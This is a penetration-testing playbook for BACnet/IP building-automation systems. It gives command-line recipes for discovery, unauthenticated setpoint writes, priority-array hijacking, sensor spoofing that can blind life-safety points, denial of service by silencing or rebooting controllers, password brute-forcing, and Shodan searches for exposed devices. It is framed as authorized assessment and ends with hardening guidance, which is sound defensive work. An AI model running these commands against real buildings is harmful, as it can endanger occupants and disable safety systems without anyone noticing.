# BACnet/IP (UDP 47808) Field Playbook

## Protocol Preconditions

**When to use:** Any assessment of building automation, HVAC, lighting, metering, access control, or life-safety systems reachable over UDP/47808.

| Requirement | Detail |
|---|---|
| Transport | BACnet/IP = UDP/47808 (`0xBAC0`), connectionless, no handshake |
| Auth | None on legacy BACnet/IP — every reachable device answers |
| Encryption | None; BACnet/SC (Annex AB) = TLS 1.3 + X.509 over `wss://`, rarely deployed |
| Success test | Only a parsed reply (I-Am, ReadProperty response, network-layer answer) proves a live peer |
| Object address | 22-bit Device ID (0–4194302); object = type + instance; property accessed per-property |
| Key property IDs | `present-value` 85, `object-list` 76, `object-name` 77, `out-of-service` 81, `priority-array` 87 |
| Key object types | analog-input 0, analog-output 1, analog-value 2, binary-output 4, file 10, schedule 17, trendlog 20, life-safety-point 21 |
| Guardrail | Active OT testing requires process-safety sign-off before writes, reboots, or comms silencing |

**Object model layout**

```
Device (one per node, instance = 22-bit Device ID)
└── Object type + instance   e.g. analog-value,1  binary-output,3
└── Property                 e.g. present-value(85), object-name(77), priority-array(87), out-of-service(81)
```

**Services that matter**

| Service | Number | Reply expected | Note |
|---|---|---|---|
| I-Am | 0 | yes | device announce: vendor id + device id + IP |
| Who-Is | 8 | via I-Am | broadcast discovery; every device answers |
| SubscribeCOV | 5 | no | change-of-value push |
| AtomicReadFile / AtomicWriteFile | 6 / 7 | yes | File object (type 10) read/write |
| ReadProperty / ReadPropertyMultiple | 12 / 14 | yes | read path |
| WriteProperty / WritePropertyMultiple | 15 / 16 | yes | impact path |
| DeviceCommunicationControl | 17 | yes | silences comms + alarms; optional cleartext password |
| ReinitializeDevice | 20 | yes | cold/warm restart; optional cleartext password |

## Enumeration — Automatic

**When to use:** First pass on any UDP/47808 target; zero-auth identity pull.

1. Confirm the port is live and serving BACnet.

```
nmap -sU -p 47808 --open -sV
```

2. Pull device identity from the Device object (vendor, model, firmware, application software version, description, location). Any response — including an error — confirms BACnet presence.

```
nmap -sU -p 47808 --script bacnet-info
nmap -sU -p 47808 --script bacnet-info --script-args full=yes -sV
```

3. Optionally run the Metasploit scanner (broadcasts Who-Is, then polls each device for model, software version, firmware, description).

```
msfconsole -qx "use auxiliary/scanner/scada/bacnet_l3; set RHOSTS <CIDR>; set RPORT 47808; run; exit"
```

## Enumeration — OIDA BACnet Module

**When to use:** Preferred path for full object-model discovery, write-path mapping, network-layer recon, and SC. Requires `pip install 'oida-ics[bacnet]'`; add `'oida-ics[bacnetsc]'` for BACnet/SC, `'oida-ics[all]'` for every protocol. Default transport is raw-UDP bacpypes3 (asyncio). The module requires a parsed reply before reporting success — a silent port becomes a timeout, not a hit.

1. Identify and enumerate.

```
oida bacnet 192.168.1.0/24
oida bacnet
oida bacnet --device-id 1234
oida bacnet -e
oida bacnet -e --values
```

2. Read individual properties. Spec syntax `TYPE:INSTANCE:PROPERTY`; short (`AI`, `AV`, `BO`, `pv`) and long (`analogInput`, `presentValue`) forms both accepted.

```
oida bacnet -r AI:1:pv
oida bacnet -r analogValue:1:presentValue
```

3. Export full device state.

```
oida bacnet --dump -o backup
```

4. Run the read-only assessment (unauthenticated access, writable-object discovery, priority-array / out-of-service inspection, schedule/calendar/alarm/trendlog review, BACnet/SC posture). Passive on the default path — no `--confirm` needed.

```
oida bacnet --assess
```

5. Map reachable subnets behind routers and BBMDs.

```
oida bacnet --networks
oida bacnet --scan-network 2
oida bacnet --scan-all-networks
```

## Enumeration — bacnet-stack (Manual)

**When to use:** Odd object types, vendor-proprietary ranges, or scripted repeatable sweeps. Build from the reference C stack `bacnet-stack` (CLI utilities `bacwi`/`bacrp`/`bacwp`/`bacepics`/`bacrd`).

```
export BACNET_IP_PORT=47808
bacwi -1
bacwi 1000 2000
bacrp device object-list
bacrp analog-input 1 present-value
bacrp analog-input 1 all
bacepics
```

## Enumeration — BAC0 (Python)

**When to use:** Scripted, same-subnet enumeration with custom object walks.

```
import BAC0, time

bacnet = BAC0.connect(ip='192.168.1.4/24')
bacnet.whois()
time.sleep(5)
for (deviceId, companyId, devIp, numDeviceId) in bacnet.devices:
    print(f"Device {deviceId} at {devIp} (vendor {companyId})")
    info = bacnet.readMultiple(f"{devIp} device {numDeviceId} all")
    print(info)
```

## Passive Recon

**When to use:** Devices broadcast I-Am on startup and after network changes; captures often yield the full inventory, live object references, and any write/control activity before you send a packet.

1. Capture and apply Wireshark/tshark display filters.

```
bacapp
bacapp.unconfirmed_service == 8
bacapp.unconfirmed_service == 0
bacapp.confirmed_service == 12
bacapp.confirmed_service == 15
bacapp.confirmed_service == 17
bacapp.confirmed_service == 20
bvlc.function == 5
```

| Filter | Meaning |
|---|---|
| `bacapp.unconfirmed_service == 8` | Who-Is discovery |
| `bacapp.unconfirmed_service == 0` | I-Am announce (vendor id, device id, IP) |
| `bacapp.confirmed_service == 12` | ReadProperty |
| `bacapp.confirmed_service == 15` | WriteProperty (setpoint/actuator change) |
| `bacapp.confirmed_service == 17` | DeviceCommunicationControl (cleartext password) |
| `bacapp.confirmed_service == 20` | ReinitializeDevice (cleartext password) |
| `bvlc.function == 5` | RegisterForeignDevice (BBMD table change) |

2. Parse the capture with `oida` to group packets into per-session client/server views, list services and object references per side, flag write/control operations, and recover cleartext DCC / ReinitializeDevice passwords.

```
oida pcap capture.pcap --protocols bacnet
```

## Unauthenticated Write → Control Action

**When to use:** Authorized validation that a write surface exists on a chosen point. WriteProperty has no access-control model; a SimpleACK means the device accepted the write.

1. Prefer a non-critical commandable object and record its pre-state (name, present-value, priority) for restoration.
2. Write the value. `-w` requires `--confirm`.

```
oida bacnet -w AV:1:pv:72.5 --confirm
```

3. Same operation via the service catalog (mutating services also require `--confirm`).

```
oida bacnet --list-services
oida bacnet --call write AV:1:pv:72.5 --confirm
```

4. Verify the change landed and restore the original value.

**Impact map**

| Object/property | Effect |
|---|---|
| analog-value / analog-output present-value | setpoint, valve/damper position, fan, pump, relay |
| binary-output present-value | on/off of a relay, lock, light circuit |
| schedule (17) present-value | operating hours; forced occupied HVAC/lighting, changed door windows |
| calendar (6) | date/holiday set shifts the same effects |

## Priority-Array Hijack

**When to use:** Overriding a scheduler or supervisory controller without touching life-safety levels, which may raise alarms.

1. Read `priority-array` (property 87) on the target commandable object to see which slots are already commanded.
2. Write `present-value` at the chosen priority level. Level 1–2 are Life Safety; 8 is Manual Operator and beats automation (9–16) without alarming.

```
oida bacnet -r AV:1:priority-array
oida bacnet -w AV:1:pv:72.5:8 --confirm
```

3. Verify the effective value, then release the slot by writing NULL / relinquish.

**Note:** The priority array is operational, not a security boundary — it decides who wins, it does not stop the write. Many controllers retain array values through a warmstart.

## Out-of-Service Sensor Spoofing

**When to use:** Decoupling an input from physical I/O so a reported value stays frozen while reality diverges (temperature reading "normal" in an overheating room, occupancy stuck "occupied", a life-safety point blinded).

1. Enumerate input objects and read their `present-value` and `out-of-service` (property 81).
2. Set `out-of-service` to TRUE on the selected input.
3. Write the frozen `present-value`.

```
oida bacnet -r AI:1:pv
oida bacnet -r AI:1:out-of-service
oida bacnet -w AI:1:out-of-service:true --confirm
oida bacnet -w AI:1:pv:21.0 --confirm
```

4. Restore: set `out-of-service` FALSE and re-read `present-value` to confirm live tracking resumed.

## Device Management — DCC and ReinitializeDevice

**When to use:** Denial-of-service / outage primitives. Both accept an optional password that is typically unset or a vendor default; both transmit that password in cleartext on legacy BACnet/IP.

1. Test the empty-password case first — most deployments ship with none.
2. Send DeviceCommunicationControl (service 17) to silence comms and alarm notifications for a set duration.

```
oida bacnet --call deviceCommunicationControl --confirm
```

3. Send ReinitializeDevice (service 20) to cold/warm restart the controller.

```
oida bacnet --call reinitializeDevice --confirm
```

4. Brute-force the management password when the empty case fails. These actions are gated behind `--confirm`.

```
oida bacnet --brute-force --confirm
oida bacnet --brute-force-dcc --confirm
oida bacnet --brute-force-reinit --confirm
oida bacnet --brute-force --passwords wordlist.txt --confirm
```

## File Objects (AtomicReadFile / AtomicWriteFile)

**When to use:** File objects (type 10) are frequently left open with no authentication and expose controller configuration, schedule definitions, and event logs.

1. Enumerate File objects and their properties.
2. Read the file contents (service 6).
3. Write back a modified file (service 7) only under authorization; many controllers allow upload of firmware or config.

```
oida bacnet -e --values
oida bacnet -r file:1:all
```

## BBMD and Foreign-Device Registration

**When to use:** Broadcasts do not cross IP subnets on their own. A BBMD forwards them, and a client can register as a foreign device (BVLC function `0x05`) so the BBMD relays all broadcast traffic to it — letting you reach devices on subnets you never had a broadcast path to.

1. Discover routers and BBMDs, then enumerate remote network numbers.

```
oida bacnet --networks
oida bacnet --scan-all-networks
```

2. Inspect BBMD foreign-device table changes in traffic with `bvlc.function == 5`.
3. Register as a foreign device (BVLC `0x05`) to receive relayed broadcasts, and enumerate from there.
4. Where authorized, rewrite the BBMD broadcast-distribution table to widen or redirect broadcast reach.
5. Replay captured UDP value-change packets directly to force a state — BACnet/IP has no session, so no handshake is required.

## BACnet/SC (Secure Connect)

**When to use:** Checking TLS posture of SC-capable controllers, or verifying whether the legacy unauthenticated path is still enabled in parallel.

1. Connect directly with a trust store, client cert, and key; TLS posture checks (version, cipher, cert hygiene, mutual-auth enforcement) run automatically per connection.

```
oida bacnet --sc wss://10.0.0.5:47800 --ca ca.pem --cert c.pem --key k.key
oida bacnet --sc wss://10.0.0.5:47800 --ca ca.pem --cert c.pem --key k.key -e
```

2. Route through an SC hub.

```
oida bacnet --sc wss://hub:443 --hub-uri wss://hub:443 --ca ca.pem --cert c.pem --key k.key
```

3. Always re-check UDP/47808 on the same device: SC-capable controllers frequently keep legacy BACnet/IP running, and the unauthenticated path still answers.

**Note:** Server-certificate verification is permissive by default (pentest-tool behavior) — encrypted but unverified unless `--ca` loads a trust store. A supplied `--cert`/`--key` is always presented to exercise mutual-auth enforcement.

## Internet-Wide Discovery

**When to use:** Locating exposed BACnet devices before you have any on-site access.

```
shodan search "port:47808 instance"
shodan search "port:47808 \"Instance ID\" \"Vendor Name\""
```

## Assessment Sequence

| Step | Action | Command |
|---|---|---|
| 1 | Confirm port + pull device identity | `nmap -sU -p 47808 --script bacnet-info` |
| 2 | Enumerate object model read-only | `oida bacnet -e --values` |
| 3 | Map commandable objects, priority-array, out-of-service inputs | `oida bacnet --assess` |
| 4 | Enumerate routers/BBMDs and remote subnets | `oida bacnet --networks` |
| 5 | Validate write access on one chosen point (authorized) | `oida bacnet -w AV:1:pv:72.5 --confirm` |
| 6 | Restore original values | `oida bacnet -w AV:1:pv:<original> --confirm` |

## ATT&CK Mapping

| Technique | ID |
|---|---|
| Unauthorized Message: Command Message | T1692.001 (formerly T0855) |
| Modify Parameter (setpoint, schedule, out-of-service) | T0836 |

## Hardening Guidance

| Layer | Control |
|---|---|
| Network | Dedicated building-automation VLAN; deny inbound UDP/47808 at the edge |
| BACnet router | Restrict broadcast and foreign-device registration to documented workstation IPs |
| Transport | Enforce BACnet/SC (TLS + mutual X.509) and disable the parallel legacy BACnet/IP path — dual-stack devices otherwise still answer unauthenticated |
| Device | Set DCC / ReinitializeDevice passwords, but do not rely on them: they travel in cleartext on legacy BACnet/IP |
